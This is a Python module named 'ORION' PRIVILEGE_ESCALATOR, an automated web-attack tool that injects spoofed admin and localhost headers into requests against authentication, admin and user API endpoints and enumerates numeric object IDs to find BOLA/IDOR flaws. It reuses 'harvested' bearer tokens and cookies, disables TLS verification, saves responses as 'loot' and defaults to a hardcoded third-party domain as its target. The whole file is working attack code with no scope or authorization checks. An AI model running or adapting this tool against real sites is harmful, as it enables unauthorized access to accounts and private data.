#!/usr/bin/env python3
"""
ORION - PRIVILEGE ESCALATION & BOLA ENGINE v1.0
Module: PRIVILEGE_ESCALATOR
"""

from __future__ import annotations

import asyncio
import concurrent.futures
from datetime import datetime, timezone
import inspect
import json
import os
from pathlib import Path
from typing import Any

import httpx

try:
    from modules.transport import SecureTransport as _ExternalSecureTransport
except ImportError:
    _ExternalSecureTransport = None

try:
    from modules.loot_logger import save_session_loot
except ImportError:
    def save_session_loot(*args: Any, **kwargs: Any) -> None:
        return None

try:
    from modules.telemetry import stream_proof
except ImportError:
    def stream_proof(*args: Any, **kwargs: Any) -> None:
        return None


MODULE = "PRIVILEGE_ESCALATOR"
VERSION = "5.3"

PRIVILEGE_HEADERS: list[dict[str, str]] = [
    {"X-Role": "admin"},
    {"X-Admin": "true"},
    {"X-User-Id": "1"},
    {"Role": "Administrator"},

    # Identity metadata
    {"X-Authenticated-User": "admin"},
    {"X-Remote-User": "admin"},
    {"X-Auth-User": "admin"},
    {"X-Principal": "admin"},

    # Proxy metadata
    {"X-Forwarded-For": "127.0.0.1"},
    {"X-Real-IP": "127.0.0.1"},

    # Authorization metadata
    {"X-Authenticated": "true"},
    {"X-Access-Level": "admin"},
    {"X-User-Role": "administrator"},
]

DEFAULT_SENSITIVE_ENDPOINTS: list[str] = [
    # Authentication
    "/api/auth",
    "/api/auth/login",
    "/api/auth/logout",
    "/api/auth/session",

    # Administration
    "/api/admin",
    "/api/admin/settings",

    # User management
    "/api/users",
    "/api/profile",

    # Dashboard
    "/api/dashboard",
    "/api/dashboard/stats",

    # Application settings
    "/api/settings",

    # Administrative interface
    "/admin",
]


class _AsyncHttpFallbackTransport:
    """Fallback async HTTP transport using httpx.AsyncClient when modules.transport is absent."""

    def __init__(self, base_url: str, timeout: float = 10.0) -> None:
        self.base_url = base_url.rstrip("/")
        self._client = httpx.AsyncClient(
            verify=False,
            follow_redirects=True,
            timeout=timeout,
        )

    async def get(self, path: str, headers: dict[str, str] | None = None) -> dict[str, Any]:
        clean_path = path if str(path).startswith("/") else f"/{path}"
        url = f"{self.base_url}{clean_path}"
        resp = await self._client.get(url, headers=headers or {})
        return {
            "status_code": resp.status_code,
            "headers": dict(resp.headers),
            "text": resp.text,
        }

    async def close(self) -> None:
        await self._client.aclose()


def _evidence_dir() -> Path:
    raw = (
        os.getenv("ORION_EVIDENCE_DIR")
        or os.getenv("NEXUS_EVIDENCE_DIR")
        or "orion_evidence"
    ).strip()
    path = Path(raw or "orion_evidence")
    path.mkdir(parents=True, exist_ok=True)
    return path


def _run_coro(coro: Any) -> Any:
    try:
        asyncio.get_running_loop()
    except RuntimeError:
        return asyncio.run(coro)
    with concurrent.futures.ThreadPoolExecutor(max_workers=1) as pool:
        return pool.submit(asyncio.run, coro).result()


async def _maybe_await(value: Any) -> Any:
    if inspect.isawaitable(value):
        return await value
    return value


class PrivilegeEscalator:
    def __init__(self, target_url: str, shared_context: dict[str, Any] | None = None) -> None:
        raw = target_url.strip()
        if "://" not in raw:
            raw = f"https://{raw}"
        self.target_url = raw.rstrip("/")
        self.shared_context = shared_context or {}
        self.endpoints = list(self.shared_context.get("endpoints") or DEFAULT_SENSITIVE_ENDPOINTS)
        self.findings: list[dict[str, Any]] = []
        self.transport: Any = None
        self.transport_mode: str = "fallback_httpx_async"

    async def __aenter__(self) -> "PrivilegeEscalator":
        if _ExternalSecureTransport is not None:
            self.transport = _ExternalSecureTransport(self.target_url)
            self.transport_mode = "modules.transport.SecureTransport"
        else:
            self.transport = _AsyncHttpFallbackTransport(self.target_url)
            self.transport_mode = "fallback_httpx_async"
        return self

    async def __aexit__(self, exc_type: Any, exc: Any, tb: Any) -> None:
        if self.transport:
            close_fn = getattr(self.transport, "close", None) or getattr(self.transport, "aclose", None)
            if callable(close_fn):
                try:
                    await _maybe_await(close_fn())
                except Exception:
                    pass

    async def _http_get(self, path: str, headers: dict[str, str] | None = None) -> tuple[int, str]:
        if not self.transport:
            return 0, ""

        req_headers = headers or {}

        if hasattr(self.transport, "get") and callable(self.transport.get):
            res = await _maybe_await(self.transport.get(path, headers=req_headers))
            if isinstance(res, dict):
                return int(res.get("status_code", 0) or 0), str(res.get("text") or "")
            return int(getattr(res, "status_code", 0) or 0), str(getattr(res, "text", "") or "")

        if hasattr(self.transport, "request") and callable(self.transport.request):
            try:
                raw_res = await _maybe_await(self.transport.request("GET", path, headers=req_headers))
            except TypeError:
                raw_res = await _maybe_await(self.transport.request("GET", path))
            if isinstance(raw_res, tuple) and len(raw_res) >= 3:
                return int(raw_res[0] or 0), str(raw_res[2] or "")
            if isinstance(raw_res, dict):
                return int(raw_res.get("status_code", 0) or 0), str(raw_res.get("text") or "")

        return 0, ""

    async def record_finding(
        self,
        title: str,
        severity: str,
        endpoint: str,
        evidence: dict[str, Any],
    ) -> None:
        finding = {
            "module": MODULE,
            "title": title,
            "severity": severity,
            "endpoint": endpoint,
            "evidence": evidence,
            "timestamp": datetime.now(timezone.utc).isoformat(),
        }
        self.findings.append(finding)

        await _maybe_await(
            stream_proof(
                "PRIVILEGE_ESCALATION_BREACH",
                endpoint,
                finding,
                f"Privilege escalation confirmed: {title}",
                {"severity": severity},
            )
        )
        await _maybe_await(
            save_session_loot(
                target=self.target_url,
                endpoint=endpoint,
                finding_type="PRIVILEGE_ESCALATION_BREACH",
                status=evidence.get("status", 200),
                headers=evidence.get("injected_headers", {}),
                body=evidence.get("sample", ""),
            )
        )

    def _get_injected_headers(self) -> dict[str, str]:
        headers: dict[str, str] = {}
        for source_key in ("headers", "active_headers"):
            src = self.shared_context.get(source_key) or {}
            if isinstance(src, dict):
                headers.update({str(k): str(v) for k, v in src.items()})

        cookies = self.shared_context.get("cookies")
        if isinstance(cookies, dict) and cookies and "Cookie" not in headers and "cookie" not in headers:
            headers["Cookie"] = "; ".join(f"{k}={v}" for k, v in cookies.items())

        harvested_tokens = self.shared_context.get("harvested_tokens") or []
        if harvested_tokens and "Authorization" not in headers:
            token = str(harvested_tokens[-1])
            if not token.startswith("Bearer "):
                token = f"Bearer {token}"
            headers["Authorization"] = token
        return headers

    async def test_header_spoofing(self, endpoint: str) -> None:
        if not self.transport:
            return

        base_headers = self._get_injected_headers()
        try:
            base_status, _ = await self._http_get(endpoint, headers=base_headers)
            for priv_header in PRIVILEGE_HEADERS:
                test_headers = dict(base_headers)
                test_headers.update(priv_header)

                status_code, body = await self._http_get(endpoint, headers=test_headers)
                is_spa_shell = (
                    '<div id="root"></div>' in body
                    or '<div id="__next"></div>' in body
                    or "<html" in body.lower()
                )
                if status_code == 200 and not is_spa_shell and len(body) > 40:
                    if base_status in (401, 403, 404):
                        await self.record_finding(
                            "Privilege Escalation via Header Spoofing",
                            "CRITICAL",
                            endpoint,
                            {
                                "injected_headers": test_headers,
                                "status": status_code,
                                "sample": body[:300],
                            },
                        )
                        break
        except Exception:
            return

    async def test_bola_idor(self) -> None:
        if not self.transport:
            return

        base_headers = self._get_injected_headers()
        bola_patterns = ["/api/users/", "/api/accounts/", "/api/orders/", "/api/documents/"]

        for pattern in bola_patterns:
            for uid in range(1, 15):
                endpoint = f"{pattern}{uid}"
                try:
                    status_code, body = await self._http_get(endpoint, headers=base_headers)
                    if status_code == 200 and len(body) > 20 and "error" not in body.lower():
                        await self.record_finding(
                            "Broken Object Level Authorization (BOLA / IDOR)",
                            "HIGH",
                            endpoint,
                            {
                                "resource_id": uid,
                                "status": status_code,
                                "sample": body[:200],
                            },
                        )
                except Exception:
                    continue

    async def run_async(self) -> dict[str, Any]:
        async with self:
            for endpoint in self.endpoints:
                await self.test_header_spoofing(endpoint)
            await self.test_bola_idor()

        report_path = _evidence_dir() / f"privesc_audit_{int(datetime.now(timezone.utc).timestamp())}.json"
        report_path.write_text(
            json.dumps(
                {
                    "module": MODULE,
                    "transport_mode": self.transport_mode,
                    "findings": self.findings,
                },
                indent=4,
            ),
            encoding="utf-8",
        )
        return {
            "status": "completed",
            "module": MODULE,
            "version": VERSION,
            "transport_mode": self.transport_mode,
            "target": self.target_url,
            "report_path": str(report_path),
            "findings_count": len(self.findings),
            "findings": self.findings,
        }


async def run_privilege_escalator(
    cognitive_operator: Any = None,
    target_url: str = "",
    shared_context: dict[str, Any] | None = None,
    **kwargs: Any,
) -> dict[str, Any]:
    default_target = (
        os.getenv("ORION_TARGET_URL")
        or os.getenv("NEXUS_TARGET_URL")
        or "https://cryptobytes.online"
    )
    resolved_target = (
        target_url
        or kwargs.get("target")
        or kwargs.get("target_url")
        or (cognitive_operator if isinstance(cognitive_operator, str) else "")
        or default_target
    )
    escalator = PrivilegeEscalator(resolved_target, shared_context)
    return await escalator.run_async()


def run(input_data: dict[str, Any] | None = None) -> dict[str, Any]:
    payload = input_data if isinstance(input_data, dict) else {}
    target = str(
        payload.get("target")
        or payload.get("target_url")
        or payload.get("base_url")
        or ""
    ).strip()
    if not target:
        return {"status": "error", "module": MODULE, "error": "Missing target URL."}

    shared_context = dict(
        payload.get("shared_context")
        if isinstance(payload.get("shared_context"), dict)
        else {}
    )
    for key in ("endpoints", "cookies", "headers", "active_headers", "harvested_tokens"):
        if key not in shared_context and key in payload:
            shared_context[key] = payload[key]

    try:
        return _run_coro(run_privilege_escalator(target_url=target, shared_context=shared_context))
    except Exception as exc:
        return {
            "status": "error",
            "module": MODULE,
            "version": VERSION,
            "target": target,
            "error": str(exc),
        }
